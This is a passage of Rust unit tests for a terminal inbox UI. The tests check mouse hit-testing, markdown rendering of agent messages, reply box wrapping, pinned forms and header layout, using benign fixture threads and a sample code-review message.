            assert_eq!(w[0].2.end + 1, w[1].2.start);
            assert_eq!(tab_hit(&app, frame, w[0].2.end, 0), None);
        }
        assert_eq!(tab_hit(&app, frame, spans.last().unwrap().2.end + 5, 0), None);
    }

    #[test]
    fn view_strip_hits_follow_the_drawn_spans() {
        let counts = [3, 5, 0, 9];
        let line = text(&view_strip(View::NeedsYou, counts, 80));
        let col = |needle: &str| line[..line.find(needle).unwrap()].chars().count() as u16;
        let hit = |x| view_strip_hit(View::NeedsYou, counts, 80, x);
        assert_eq!(hit(0), None, "leading space");
        assert_eq!(hit(col("‹")), Some(StripHit::Prev));
        assert_eq!(hit(col("Needs you")), Some(StripHit::View(View::NeedsYou)));
        assert_eq!(hit(col("Active 5") + 7), Some(StripHit::View(View::Active)), "the count is the view's too");
        assert_eq!(hit(col("Active") - 2), None, "separator");
        assert_eq!(hit(col("Done")), Some(StripHit::View(View::Done)));
        assert_eq!(hit(col("All")), Some(StripHit::View(View::All)));
        assert_eq!(hit(col("›")), Some(StripHit::Next));
        assert_eq!(hit(col("›") + 1), None, "past the end");
        let narrow = text(&view_strip(View::All, counts, 20));
        let at = narrow.find("Active").map(|b| narrow[..b].chars().count() as u16).unwrap();
        assert_eq!(view_strip_hit(View::All, counts, 20, at), Some(StripHit::View(View::Active)));
    }

    #[test]
    fn card_at_maps_rows_to_cards_past_the_offset() {
        let inner = Rect::new(1, 3, 30, 10);
        assert_eq!(card_at(inner, 0, 5, 2), None, "above");
        assert_eq!(card_at(inner, 0, 5, 3), Some(0));
        assert_eq!(card_at(inner, 0, 5, 4), Some(0));
        assert_eq!(card_at(inner, 0, 5, 5), None, "spacer");
        assert_eq!(card_at(inner, 0, 5, 6), Some(1));
        assert_eq!(card_at(inner, 2, 5, 3), Some(2), "offset");
        assert_eq!(card_at(inner, 2, 5, 9), Some(4));
        assert_eq!(card_at(inner, 2, 5, 12), None, "past the last card");
        assert_eq!(card_at(inner, 0, 5, 13), None, "below");
    }

    #[test]
    fn inbox_hit_lands_on_what_is_drawn() {
        let mut app = inbox_app();
        let frame = Rect::new(0, 0, 120, 30);
        let screen: Vec<String> = render(&app, 120, 30).lines().map(str::to_string).collect();
        let threads = app.inbox.threads().to_vec();
        for (pos, &i) in app.inbox.rows().iter().enumerate() {
            let title = title_of(&threads[i]);
            let in_list = |l: &String| l.chars().take(48).collect::<String>().contains(title.as_str());
            let row = screen.iter().position(in_list).unwrap() as u16;
            assert_eq!(inbox_hit(&app, frame, 5, row), Some(InboxHit::Card(pos)), "{title}");
            assert_eq!(inbox_hit(&app, frame, 5, row + 2), Some(InboxHit::ListBlank), "spacer under {title}");
        }
        let strip = &screen[1];
        let col = strip[..strip.find('‹').unwrap()].chars().count() as u16;
        assert_eq!(inbox_hit(&app, frame, col, 1), Some(InboxHit::Strip(StripHit::Prev)));
        let hint = screen.iter().position(|l| l.contains("this thread takes no replies")).unwrap() as u16;
        assert_eq!(inbox_hit(&app, frame, 60, hint), Some(InboxHit::Hint));
        assert_eq!(inbox_hit(&app, frame, 60, hint - 1), Some(InboxHit::Thread));
        assert_eq!(inbox_hit(&app, frame, 60, 1), Some(InboxHit::Thread), "border");
        assert_eq!(inbox_hit(&app, frame, 60, 0), None, "tab line");
        assert_eq!(inbox_hit(&app, frame, 60, 29), None, "help bar");
        let sel = app.inbox.rows()[app.selected()];
        let mut inbox = Inbox::default();
        inbox.threads = threads;
        inbox.threads[sel].compose = Some(Default::default());
        app.set_inbox(inbox);
        let screen: Vec<String> = render(&app, 120, 30).lines().map(str::to_string).collect();
        let top = screen.iter().position(|l| l.contains("╭ r reply")).unwrap() as u16;
        for row in top..top + 3 {
            assert_eq!(inbox_hit(&app, frame, 60, row), Some(InboxHit::Input), "row {row}");
        }
        assert_eq!(inbox_hit(&app, frame, 60, top - 1), Some(InboxHit::Thread));
    }

    #[test]
    fn reply_box_wraps_grows_and_follows_the_cursor() {
        let mut app = inbox_app();
        let sel = app.inbox.rows()[app.selected()];
        let mut inbox = Inbox::default();
        inbox.threads = app.inbox.threads().to_vec();
        inbox.threads[sel].compose = Some(Default::default());
        app.set_inbox(inbox);
        app.on_key(KeyEvent::from(KeyCode::Char('r')));
        assert_eq!(app.inbox.focus, InboxFocus::Input);
        let frame = Rect::new(0, 0, 120, 30);
        let draw = |app: &App| {
            let mut term = Terminal::new(TestBackend::new(120, 30)).unwrap();
            term.draw(|f| draw(f, app)).unwrap();
            let buf = term.backend().buffer().clone();
            let screen: Vec<String> =
                (0..30).map(|y| (0..120).map(|x| buf[(x, y)].symbol().to_string()).collect()).collect();
            let top = screen.iter().position(|l| l.contains("╭ enter sends")).unwrap();
            let bottom = top + screen[top..].iter().position(|l| l.contains('╰')).unwrap();
            let border = &screen[top];
            let left = border.chars().position(|c| c == '╭').unwrap();
            let right = border.chars().position(|c| c == '╮').unwrap();
            let rows: Vec<String> =
                screen[top + 1..bottom].iter().map(|l| l.chars().skip(left + 1).take(right - left - 1).collect()).collect();
            let caret = term.get_cursor_position().unwrap();
            (top as u16, bottom as u16, left as u16 + 1, rows, (caret.x, caret.y))
        };
        let typed = |app: &mut App, s: &str| s.chars().for_each(|c| app.on_key(KeyEvent::from(KeyCode::Char(c))));

        let (_, _, _, rows, _) = draw(&app);
        assert_eq!(rows.len(), 1);
        assert!(rows[0].starts_with("reply to the owner"), "{rows:?}");

        let (_, _, x0, rows, _) = draw(&app);
        let width = rows[0].chars().count();
        let text = format!("start{}END", "x".repeat(width * 2));
        typed(&mut app, &text);
        let (top, bottom, _, rows, caret) = draw(&app);
        assert_eq!(rows.len(), 3, "{rows:?}");
        assert!(rows[0].starts_with("start"));
        assert_eq!(rows.concat().trim_end(), text);
        let end = rows[2].trim_end().chars().count() as u16;
        assert_eq!(caret, (x0 + end, top + 3));
        for row in top..=bottom {
            assert_eq!(inbox_hit(&app, frame, x0 + 1, row), Some(InboxHit::Input), "row {row}");
        }
        assert_eq!(inbox_hit(&app, frame, x0 + 1, top - 1), Some(InboxHit::Thread));

        app.on_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::ALT));
        typed(&mut app, "next");
        let (_, _, _, rows, _) = draw(&app);
        assert_eq!(rows.len(), 4);
        assert_eq!(rows[3].trim_end(), "next");

        for _ in 0..5 {
            app.on_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::SHIFT));
        }
        typed(&mut app, "tail");
        let (top, bottom, _, rows, caret) = draw(&app);
        assert_eq!(rows.len(), textarea::MAX_ROWS as usize);
        assert_eq!(rows[5].trim_end(), "tail");
        assert!(!rows.iter().any(|r| r.starts_with("start")), "scrolled past the top");
        assert_eq!(caret, (x0 + 4, top + 6));
        assert_eq!(inbox_hit(&app, frame, x0 + 1, bottom), Some(InboxHit::Input));
        assert_eq!(inbox_hit(&app, frame, x0 + 1, top), Some(InboxHit::Input));

        app.on_key(KeyEvent::from(KeyCode::Enter));
        let (_, _, _, rows, _) = draw(&app);
        assert_eq!(rows.len(), 1);
    }

    #[test]
    fn prompt_scrolls_to_the_caret() {
        let mut app = App::new(PathBuf::from("/tmp"));
        app.on_key(KeyEvent::from(KeyCode::Char(':')));
        let text = format!("exec {}Z", "a".repeat(60));
        text.chars().for_each(|c| app.on_key(KeyEvent::from(KeyCode::Char(c))));
        let mut term = Terminal::new(TestBackend::new(40, 10)).unwrap();
        term.draw(|f| draw(f, &app)).unwrap();
        let buf = term.backend().buffer().clone();
        let line: String = (0..40).map(|x| buf[(x, 8)].symbol().to_string()).collect();
        assert!(line.starts_with(": "), "{line:?}");
        assert!(line.trim_end().ends_with('Z'), "{line:?}");
        let caret = term.get_cursor_position().unwrap();
        assert_eq!((caret.x, caret.y), (39, 8));
    }

    const LLM_MESSAGE: &str = "## Review summary

I checked **4 comments** from Greptile:

- `parse_port` overflows on `0`
- the retry loop never backs off
  - nested: also in `connect`

```rust
fn parse(s: &str) -> u16 {
\ts.parse().unwrap()
}
```

> CI is green on the branch.

See [PR 6900](https://github.com/o/r/pull/6900).";

    fn message_app(message: &str) -> App {
        let mut t = dthread("#6900 fix `parse_port`", State::NeedsYou, Some("review **drafts**"));
        t.id = 1;
        t.owner = "bab-disp-id".into();
        t.feed = vec![crate::inbox::FeedItem::markdown(1, 0, "m", message)];
        let mut inbox = Inbox::default();
        inbox.threads = vec![t];
        let mut app = App::new(PathBuf::from("/tmp"));
        app.set_inbox(inbox);
        app.on_key(KeyEvent::from(KeyCode::Char('4')));
        app.on_key(KeyEvent::from(KeyCode::Enter));
        app
    }

    fn qr_box(buf: &ratatui::buffer::Buffer) -> Option<(u16, u16, u16, u16)> {
        let white = super::super::qr::WHITE;
        let hits: Vec<_> = buf.area.positions().filter(|&p| buf[p].fg == white || buf[p].bg == white).collect();
        let (x0, x1) = (hits.iter().map(|p| p.x).min()?, hits.iter().map(|p| p.x).max()?);
        let (y0, y1) = (hits.iter().map(|p| p.y).min()?, hits.iter().map(|p| p.y).max()?);
        Some((x0, y0, x1 - x0 + 1, y1 - y0 + 1))
    }

    fn draw_buffer(app: &App, w: u16, h: u16) -> ratatui::buffer::Buffer {
        let mut term = Terminal::new(TestBackend::new(w, h)).unwrap();
        term.draw(|f| draw(f, app)).unwrap();
        term.backend().buffer().clone()
    }

    fn rows_of(buf: &ratatui::buffer::Buffer) -> Vec<String> {
        let a = buf.area;
        (0..a.height).map(|y| (0..a.width).map(|x| buf[(x, y)].symbol().to_string()).collect()).collect()
    }

    fn find_cell(rows: &[String], needle: &str) -> (u16, u16) {
        let y = rows.iter().position(|r| r.contains(needle)).unwrap_or_else(|| panic!("{needle}:\n{}", rows.join("\n")));
        let x = rows[y][..rows[y].find(needle).unwrap()].chars().count();
        (x as u16, y as u16)
    }

    #[test]
    fn thread_pane_renders_a_typical_llm_message() {
        let app = message_app(LLM_MESSAGE);
        let buf = draw_buffer(&app, 100, 34);
        let rows = rows_of(&buf);
        if std::env::var_os("SHOW_INBOX").is_some() {
            println!("{}", rows.join("\n"));
        }
        let screen = rows.join("\n");
        for gone in ["##", "**", "```", "`parse_port`", "](https"] {
            assert!(!screen.contains(gone), "{gone} in\n{screen}");
        }
        let style = |needle: &str| buf[find_cell(&rows, needle)].style();
        let heading = style("Review summary");
        assert_eq!((heading.fg, heading.add_modifier.contains(Modifier::BOLD)), (Some(ACCENT), true));
        assert!(style("4 comments").add_modifier.contains(Modifier::BOLD));
        assert_eq!(style("parse_port overflows").bg, markdown::CODE.bg);
        assert!(screen.contains("• parse_port overflows on 0"), "{screen}");
        assert!(screen.contains("  • nested: also in connect"), "{screen}");
        let (x, y) = find_cell(&rows, "fn parse(s: &str)");
        assert_eq!(buf[(x, y)].style().bg, markdown::CODE.bg);
        assert!(rows[y as usize + 1].contains("    s.parse().unwrap()"), "{screen}");
        assert_eq!(buf[(98 - 1, y)].style().bg, markdown::CODE.bg, "padded to the pane's inner edge");
        assert!(screen.contains("│ CI is green on the branch."), "{screen}");
        assert!(style("PR 6900").add_modifier.contains(Modifier::UNDERLINED));
        assert!(screen.contains("See PR 6900 (https://github.com/o/r/pull/6900)."), "{screen}");
        assert!(style("drafts").add_modifier.contains(Modifier::BOLD));
        let y = rows.iter().position(|r| r.chars().skip(40).collect::<String>().contains("#6900 fix parse_port")).unwrap();
        let x = 40 + rows[y].chars().skip(40).collect::<String>().find("parse_port").unwrap() as u16;
        assert_eq!(buf[(x, y as u16)].style().bg, markdown::CODE.bg);
    }

    #[test]
    fn thread_pane_lays_out_a_table() {
        let mut app = message_app("Checks:\n\n| check | took | result |\n|:--|--:|:-:|\n| `cargo test` | 41s | ok |\n| e2e | 3m | failing |");
        let buf = draw_buffer(&app, 100, 20);
        let rows = rows_of(&buf);
        if std::env::var_os("SHOW_INBOX").is_some() {
            println!("{}", rows.join("\n"));
        }
        let screen = rows.join("\n");
        let (x, y) = find_cell(&rows, "check       took  result");
        assert!(buf[(x, y)].style().add_modifier.contains(Modifier::BOLD), "bold header");
        let rule = &rows[y as usize + 1];
        assert_eq!(rule.chars().skip(x as usize).take_while(|c| *c == '─').count(), 25, "{screen}");
        assert!(buf[(x, y + 1)].style().add_modifier.contains(Modifier::DIM), "dim rule");
        let (cx, cy) = find_cell(&rows, "cargo test   41s    ok");
        assert_eq!((cx, cy), (x, y + 2), "{screen}");
        assert_eq!(buf[(cx, cy)].style().bg, markdown::CODE.bg, "inline code keeps its tint");
        assert_eq!(find_cell(&rows, "e2e           3m  failing"), (x, y + 3), "{screen}");
        app.on_key(KeyEvent::from(KeyCode::Char('m')));
        assert!(render(&app, 100, 20).contains("| `cargo test` | 41s | ok |"));
    }

    #[test]
    fn m_toggles_the_raw_source() {
        let mut app = message_app(LLM_MESSAGE);
        app.on_key(KeyEvent::from(KeyCode::Char('m')));
        assert!(app.inbox.raw);
        let screen = render(&app, 100, 34);
        assert!(screen.contains("╭ Thread · raw "), "{screen}");
        assert!(screen.contains("## Review summary"), "{screen}");
        assert!(screen.contains("I checked **4 comments** from Greptile:"), "{screen}");
        assert!(screen.contains("```rust"), "{screen}");
        assert!(screen.contains("review **drafts**"), "{screen}");
        app.on_key(KeyEvent::from(KeyCode::Char('m')));
        assert!(!render(&app, 100, 34).contains("```rust"));
    }

    #[test]
    fn the_pane_scroll_bound_is_exact() {
        let long: String = (1..=40).map(|i| format!("- item {i} with a few words to wrap\n")).collect();
        let table = "| a | b |\n|---|--:|\n| 1 | 2 |\n| `x` | 3 |\n";
        let mut app = message_app(&format!("{table}\n{long}\n{table}\nTHE END"));
        render(&app, 80, 24);
        app.on_key(KeyEvent::from(KeyCode::Char('G')));
        let rows: Vec<String> = render(&app, 80, 24).lines().map(str::to_string).collect();
        let (_, end) = find_cell(&rows, "THE END");
        let (_, hint) = find_cell(&rows, "this thread takes no replies");
        assert_eq!(end + 1, hint, "{}", rows.join("\n"));
        let scroll = app.inbox.scroll;
        app.on_key(KeyEvent::from(KeyCode::Down));
        assert_eq!(app.inbox.scroll, scroll);
    }

    fn feed_app(n: u64, compose: Option<crate::inbox::Compose>) -> App {
        let mut t = dthread("#6900 feat/agent-run-cost-event", State::NeedsYou, Some("review drafts"));
        t.id = 1;
        t.owner = "bab-disp-id".into();
        t.key = Some("pr-6900".into());
        t.link = Some("https://x/pr/6900".into());
        t.actions = vec![
            crate::inbox::Action { id: "retry".into(), label: "Retry".into(), ..Default::default() },
            crate::inbox::Action { id: "done".into(), label: "Done".into(), done: true, ..Default::default() },
        ];
        t.feed = (1..=n)
            .map(|i| crate::inbox::FeedItem::markdown(i, i * 60, &format!("m{i}"), &format!("message {i}")))
            .collect();
        t.compose = compose;
        let mut inbox = Inbox::default();
        inbox.threads = vec![t];
        let mut app = App::new(PathBuf::from("/tmp"));
        app.set_inbox(inbox);
        app.on_key(KeyEvent::from(KeyCode::Char('4')));
        app.on_key(KeyEvent::from(KeyCode::Enter));
        app
    }

    fn pane_part(row: &str) -> String {
        row.chars().skip(40).collect()
    }

    #[test]
    fn the_header_stays_put_while_the_feed_scrolls_newest_first() {
        let mut app = feed_app(20, None);
        let rows = rows_of(&draw_buffer(&app, 100, 24));
        if std::env::var_os("SHOW_INBOX").is_some() {
            println!("{}", rows.join("\n"));
        }
        let pane: Vec<String> = rows.iter().map(|r| pane_part(r)).collect();
        assert!(pane[2].starts_with("│#6900 feat/agent-run-cost-event ↗ "), "{}", pane.join("\n"));
        assert!(pane[3].starts_with("│● review drafts  ·  ") && pane[3].ends_with(" bab-disp · pr-6900│"), "{:?}", pane[3]);
        assert_eq!(pane[4], format!("│{:58}│", "[1] Retry  [2] Done ✓  [o] VS Code  [t] Terminal  [l] Logs"));
        assert_eq!(pane[5], format!("│{:58}│", "[p] Port"));
        assert_eq!(pane[6], format!("├{}┤", "─".repeat(58)), "separator joined to the border");
        assert!(pane[7].trim_end_matches('│').trim_end().ends_with("  bab-disp"), "{:?}", pane[7]);
        assert!(pane[8].contains("message 20"), "{:?}", pane[8]);
        let header: Vec<String> = pane[1..=6].to_vec();

        app.on_key(KeyEvent::from(KeyCode::Char('G')));
        assert!(app.inbox.scroll > 0);
        let pane: Vec<String> = rows_of(&draw_buffer(&app, 100, 24)).iter().map(|r| pane_part(r)).collect();
        assert_eq!(pane[1..=6], header[..], "pinned");
        assert!(!pane.iter().any(|r| r.contains("message 20")));
        assert!(pane[20].contains("message 1 "), "{}", pane.join("\n"));
        assert!(pane[21].contains("this thread takes no replies"));

        let frame = Rect::new(0, 0, 100, 24);
        for row in 2..=7 {
            assert_eq!(inbox_hit(&app, frame, 60, row), Some(InboxHit::Thread), "row {row}");
        }
        assert_eq!(inbox_hit(&app, frame, 60, 21), Some(InboxHit::Hint));
        let max = app.inbox.scroll;
        let wheel = crossterm::event::MouseEvent {
            kind: crossterm::event::MouseEventKind::ScrollUp,
            column: 60,
            row: 3,
            modifiers: KeyModifiers::NONE,
        };
        app.on_mouse(&wheel, frame);
        assert_eq!(app.inbox.scroll, max - 3);
    }

    #[test]
    fn the_composer_draws_its_hint_under_the_box_and_hits_agree() {
        let hint = "Starts an agent with your message, then waits for it to finish and posts the result";
        let compose = crate::inbox::Compose {
            placeholder: Some("Instructions for this PR…".into()),
            hint: Some(hint.into()),
        };
        let mut app = feed_app(3, Some(compose));
        let frame = Rect::new(0, 0, 100, 24);
        let check = |app: &App, box_rows: u16| {
            let pane: Vec<String> = rows_of(&draw_buffer(app, 100, 24)).iter().map(|r| pane_part(r)).collect();
            assert_eq!(pane[21], format!("│{}│", truncate(hint, 58)), "{}", pane.join("\n"));
            assert!(pane[21].contains('…'));
            let top = 21 - box_rows - 2;
            assert!(pane[top as usize].starts_with("│╭"), "{}", pane.join("\n"));
            assert!(pane[20].starts_with("│╰"), "{}", pane.join("\n"));
            for row in top..=21 {
                assert_eq!(inbox_hit(app, frame, 60, row), Some(InboxHit::Input), "row {row}");
            }
            assert_eq!(inbox_hit(app, frame, 60, top - 1), Some(InboxHit::Thread));
            assert_eq!(inbox_hit(app, frame, 60, 3), Some(InboxHit::Thread), "header");
            pane
        };
        let pane = check(&app, 1);
        assert!(pane[19].contains("Instructions for this PR…"), "{}", pane.join("\n"));

        app.on_key(KeyEvent::from(KeyCode::Char('r')));
        let typed = "y".repeat(56 * 2 + 5);
        typed.chars().for_each(|c| app.on_key(KeyEvent::from(KeyCode::Char(c))));
        check(&app, 3);
        app.on_mouse(
            &crossterm::event::MouseEvent {
                kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left),
                column: 60,
                row: 21,
                modifiers: KeyModifiers::NONE,
            },
            frame,
        );
        assert_eq!(app.inbox.focus, InboxFocus::Input);
        assert_eq!(app.inbox.reply.as_ref().unwrap().line.input(), typed);
    }

    fn form_feed_app(n: usize) -> App {
        use crate::inbox::form::{ChoiceOption, Form, Question, QuestionKind};
        let mut app = feed_app(3, None);
        let mut questions = vec![Question {
            id: "c-1".into(),
            label: "greptile on `src/cost.ts:42`".into(),
            context: Some("> Consider batching these writes.".into()),
            required: true,
            under: None,
            when: None,
            kind: QuestionKind::Choice {
                options: vec![
                    ChoiceOption { id: "post".into(), label: "Post the reply".into(), description: None },
                    ChoiceOption { id: "skip".into(), label: "Don't reply".into(), description: None },
                ],
                multiple: false,
                default: Some(crate::inbox::form::ChoiceDefault::One("post".into())),
            },
        }];
        questions.extend((2..=n).map(|i| Question {
            id: format!("q-{i}"),
            label: format!("Question {i}?"),
            context: None,
            required: false,
            under: None,
            when: None,
            kind: QuestionKind::Confirm { yes: None, no: None, default: None },
        }));
        let form = Form { id: "drafts".into(), title: Some("Replies to post".into()), submit: "Post".into(), questions };
        let mut t = app.selected_inbox_thread().unwrap().clone();
        let blocks = vec![crate::inbox::Block::Form(form)];
        let record = crate::inbox::FormRecord::open("drafts");
        let kind = crate::inbox::ItemKind::Message { id: "m4".into(), blocks, edited: false, withdrawn: false, form: Some(record) };
        t.feed.push(crate::inbox::FeedItem { seq: 4, at: 240, kind });
        let mut inbox = Inbox::default();
        inbox.threads = vec![t];
        app.set_inbox(inbox);
        app
    }

    fn press(app: &mut App, frame: Rect, kind: crossterm::event::MouseEventKind, row: u16) {
        app.on_mouse(&crossterm::event::MouseEvent { kind, column: 60, row, modifiers: KeyModifiers::NONE }, frame);
    }

    #[test]
    fn open_forms_are_pinned_between_the_header_and_the_feed_and_hits_agree() {
        let mut app = form_feed_app(2);
        let frame = Rect::new(0, 0, 100, 24);
        let pane: Vec<String> = rows_of(&draw_buffer(&app, 100, 24)).iter().map(|r| pane_part(r)).collect();
        if std::env::var_os("SHOW_INBOX").is_some() {
            println!("{}", pane.join("\n"));
        }
        assert_eq!(pane[6], format!("├{}┤", "─".repeat(58)));
        assert!(pane[7].starts_with("│╭ Replies to post ─") && pane[7].ends_with("─ open form ╮│"), "{:?}", pane[7]);
        assert_eq!(pane[8], format!("││ {:54} ││", "  1/2 greptile on src/cost.ts:42"));
        assert_eq!(pane[9], format!("││ {:54} ││", "    (•) Post the reply   ( ) Don't reply"));
        assert_eq!(pane[10], format!("││ {:54} ││", "  2/2 Question 2?"));
        assert_eq!(pane[12], format!("││ {:54} ││", "[Tab] next  [Space] pick  [e] edit  [Enter] Confirm"));
        assert_eq!(pane[13], format!("│╰{}╯│", "─".repeat(56)));
        assert!(pane[14].trim_end_matches('│').trim_end().ends_with("  bab-disp"), "{}", pane.join("\n"));
        assert!(pane[15].contains("form: Replies to post · open, pinned above"), "{}", pane.join("\n"));

        let spot = |question| Some(InboxHit::Form(Some(FormSpot { form: 0, question })));
        assert_eq!(inbox_hit(&app, frame, 60, 6), Some(InboxHit::Thread));
        assert_eq!(inbox_hit(&app, frame, 60, 7), spot(None));
        assert_eq!(inbox_hit(&app, frame, 60, 8), spot(Some(0)));
        assert_eq!(inbox_hit(&app, frame, 60, 11), spot(Some(1)));
        assert_eq!(inbox_hit(&app, frame, 60, 12), spot(None));
        assert_eq!(inbox_hit(&app, frame, 60, 14), Some(InboxHit::Thread));

        press(&mut app, frame, crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left), 11);
        assert_eq!(app.inbox.focus, InboxFocus::Form);
        assert_eq!(app.inbox.form.as_ref().map(|e| e.question), Some(1));
        let pane: Vec<String> = rows_of(&draw_buffer(&app, 100, 24)).iter().map(|r| pane_part(r)).collect();
        assert_eq!(pane[10], format!("││ {:54} ││", "› 2/2 Question 2?"));
        app.on_key(KeyEvent::from(KeyCode::Tab));
        let pane: Vec<String> = rows_of(&draw_buffer(&app, 100, 24)).iter().map(|r| pane_part(r)).collect();
        assert!(pane[9].contains("Consider batching these writes."), "{}", pane.join("\n"));
        assert!(pane[14].starts_with("│╰"), "{}", pane.join("\n"));
    }

    #[test]
    fn a_tall_form_takes_half_the_pane_and_scrolls_to_the_cursor() {
        let mut app = form_feed_app(12);
        let frame = Rect::new(0, 0, 100, 24);
        let pane: Vec<String> = rows_of(&draw_buffer(&app, 100, 24)).iter().map(|r| pane_part(r)).collect();
        assert!(pane[7].starts_with("│╭ Replies to post"), "{}", pane.join("\n"));
        assert!(pane[17].trim_end_matches('│').trim_end().ends_with("  bab-disp"), "{}", pane.join("\n"));
        assert_eq!(inbox_hit(&app, frame, 60, 16), Some(InboxHit::Form(Some(FormSpot { form: 0, question: Some(4) }))));
        assert_eq!(inbox_hit(&app, frame, 60, 17), Some(InboxHit::Thread));
        app.on_key(KeyEvent::from(KeyCode::Tab));
        app.on_key(KeyEvent::from(KeyCode::BackTab));
        let pane: Vec<String> = rows_of(&draw_buffer(&app, 100, 24)).iter().map(|r| pane_part(r)).collect();
        assert!(pane[7..=16].iter().any(|r| r.contains("› 12/12 Question 12?")), "{}", pane.join("\n"));
        assert!(!pane[7..=16].iter().any(|r| r.contains("Replies to post")), "scrolled past the top border");
        let scrolled = app.inbox.forms_scroll();
        assert!(scrolled > 0);
        press(&mut app, frame, crossterm::event::MouseEventKind::ScrollUp, 10);
        assert_eq!(app.inbox.forms_scroll(), scrolled - 3);
        draw_buffer(&app, 100, 24);
        assert_eq!(app.inbox.forms_scroll(), scrolled - 3);
        app.on_key(KeyEvent::from(KeyCode::Char('e')));
        assert_eq!(inbox_hit(&app, frame, 60, 21), Some(InboxHit::Hint));
    }

    #[test]
    fn header_lines_cut_align_and_wrap() {
        let line = |left: &str, right: Option<&str>| HeaderRow::Line {
            left: vec![(Tone::Title, left.to_string())],
            right: right.map(str::to_string),
        };
        let texts = |rows: &[HeaderRow], w: u16| header_lines(rows, w, false).iter().map(text).collect::<Vec<_>>();
        assert_eq!(texts(&[line("chip", Some("owner · key"))], 20), ["chip     owner · key"]);
        assert_eq!(texts(&[line("a long chip line", Some("owner"))], 20), ["a long chip l… owner"]);
        assert_eq!(texts(&[line("a long chip line", Some("owner"))], 10), ["a long ch…"]);
        assert_eq!(texts(&[line("fix `parse_port` everywhere", None)], 16), ["fix parse_port …"]);
        let b = |s: &str| vec![(Tone::Plain, s.to_string())];
        let buttons = HeaderRow::Buttons(vec![b("[1] Retry"), b("[2] Done"), b("[o] VS Code")]);
        assert_eq!(texts(std::slice::from_ref(&buttons), 40), ["[1] Retry  [2] Done  [o] VS Code"]);
        assert_eq!(texts(std::slice::from_ref(&buttons), 20), ["[1] Retry  [2] Done", "[o] VS Code"]);
        assert_eq!(texts(std::slice::from_ref(&buttons), 6), ["[1] R…", "[2] D…", "[o] V…"]);
    }

    #[test]
    fn a_card_title_renders_inline_code_without_backticks() {
        let mut t = dthread("fix `parse_port` *now*", State::NeedsYou, None);
        t.updated_at = 1000;
        let [l1, _] = card_lines(&t, 40, false, true, 1000, 0);
        assert!(text(&l1).starts_with(" fix parse_port now  ") && text(&l1).ends_with(" now "), "{l1:?}");
        assert_eq!(l1.width(), 40);
        let code = l1.spans.iter().find(|s| s.content == "parse_port").unwrap();
        assert_eq!(code.style.bg, markdown::CODE.bg);
        assert!(l1.spans.iter().find(|s| s.content == "now").unwrap().style.add_modifier.contains(Modifier::ITALIC));
        let [cut, _] = card_lines(&t, 12, false, true, 1000, 0);
        assert_eq!(text(&cut), " fix parse… ");
        assert_eq!(cut.spans.iter().find(|s| s.content == "parse…").unwrap().style.bg, markdown::CODE.bg);
    }

    #[test]
    fn tiny_inbox_keeps_the_selected_card_visible() {
        let mut app = inbox_app();
        for _ in 0..4 {
            app.on_key(KeyEvent::from(KeyCode::Down));
        }
        let screen = render(&app, 30, 8);
        assert!(screen.contains("▌image"), "{screen}");
        for _ in 0..4 {
            app.on_key(KeyEvent::from(KeyCode::Up));
        }
        let screen = render(&app, 30, 8);
        assert!(screen.contains("▌#6"), "{screen}");
    }

    #[test]
    fn the_focus_mark_takes_focus_mark_width_columns_the_tab_hit_test_skips() {
        assert_eq!(cols(FOCUS_MARK), FOCUS_MARK_WIDTH as usize);
    }

    #[test]
    fn inline_code_stands_out_on_the_selected_cards_tint_with_its_own_foreground() {
        let (Some(Color::Indexed(code)), Color::Indexed(card)) = (markdown::CODE.bg, CARD_TINT) else {
            panic!("grayscale tints expected")
        };
        assert!(code > card, "code {code} is lighter than the card tint {card}");
        assert!(markdown::CODE.fg.is_some());
    }
}
